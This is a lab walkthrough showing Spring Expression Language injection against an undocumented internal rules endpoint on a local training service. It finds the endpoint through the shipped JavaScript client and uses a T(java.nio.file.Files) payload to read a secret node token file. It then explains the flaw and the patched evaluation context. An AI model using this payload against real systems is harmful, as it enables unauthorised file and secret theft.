# Walkthrough: Internal approval rules (REST-08)

**Engine:** Spring Expression Language (spring-expression 6.2.1) on Java 21 (worker `api-internal-rules`) ·
**Account:** `priya.raman` · **API:** REST, `http://127.0.0.1:8580/api/v2`

## 1. What the document lists

Sign in as `priya.raman` and copy the key from **My account → API access**. The OpenAPI document lists the
public resources:

```bash
curl -s http://127.0.0.1:8580/api/openapi.json | jq -r '.paths | keys[]' | tr '\n' ' '
```

```
/batch /customers /customers/{account}/statement /ledger /me /messages/preview /messages/templates /notifications/check /payments /products /quotes/preview /receipts/{payment_id} /reports /reports/{report_id}/render /webhooks /webhooks/{name}/test
```

Nothing about the approval routing rules that NexaFlow's own workflow designer edits.

## 2. Read the client NexaFlow ships

The **Developers** page links the JavaScript client `/static/js/api-client.js`:

```bash
curl -s http://127.0.0.1:8580/static/js/api-client.js | grep -n -A3 evaluateRule
```

```
108:    evaluateRule({ condition, request } = {}) {
109-      return this.request("POST", "/internal/rules/evaluate", { body: { condition, request } });
110-    }
```

The comment above it says it is used by the workflow designer's rule editor and is *not part of the public
API*. Under the v2 base it is `POST /api/v2/internal/rules/evaluate`, with a `condition` and a `request` (a
purchase request number).

## 3. Call it

```bash
curl -s http://127.0.0.1:8580/api/v2/internal/rules/evaluate -H "X-API-Key: <your key from /account>" \
  -H "Content-Type: application/json" -d '{"condition":"amount > 25000 and department == '"'"'Finance'"'"'","request":"PR-2026-0002"}'
# {"matched":false,"request":"PR-2026-0002","value":false}

curl -s http://127.0.0.1:8580/api/v2/internal/rules/evaluate -H "X-API-Key: <your key from /account>" \
  -H "Content-Type: application/json" -d '{"condition":"amount >","request":"PR-2026-0002"}'
# {"error":{"code":"invalid_condition","message":"Condition error: Expression [amount >] @7: EL1042E: Problem parsing right operand"}}
```

`EL1042E` is a Spring Expression Language error code, and the response returns the condition's value, not
only true or false.

## 4. Read the node token

SpEL reaches Java classes with `T(...)`:

```bash
curl -s http://127.0.0.1:8580/api/v2/internal/rules/evaluate -H "X-API-Key: <your key from /account>" \
  -H "Content-Type: application/json" \
  -d "{\"condition\":\"T(java.nio.file.Files).readString(T(java.nio.file.Paths).get('/srv/worker/secrets/node-token'))\",\"request\":\"PR-2026-0002\"}"
```

```json
{"matched":false,"request":"PR-2026-0002","value":"b5e011da710e863b45eb8f2724fdf69b"}
```

`value` is the 32-hex node token of the rules service, and the lab page reports *The rendering node's private
token was read and returned by rule.evaluate*.

## 5. Why it works

Leaving an endpoint out of the OpenAPI document does not make it unreachable: the gateway serves it to any valid
key with the workflow edit permission, and the shipped client names it. Behind it, `evaluateVulnerable()` runs
`expression.getValue(new StandardEvaluationContext(request))`, which resolves any Java type and calls any method.

## 6. The fix

Switch to the patched build and repeat step 4: `422 {"error":{"code":"invalid_condition","message":"The
condition is not valid: unsupported expression."}}`. `evaluateSecure()` uses
`SimpleEvaluationContext.forReadOnlyDataBinding()` (properties of the purchase request and operators only) and
requires a Boolean result. A condition such as `department == 'Customer Success' and amount < 5000` still gives
`{"matched":true}`.
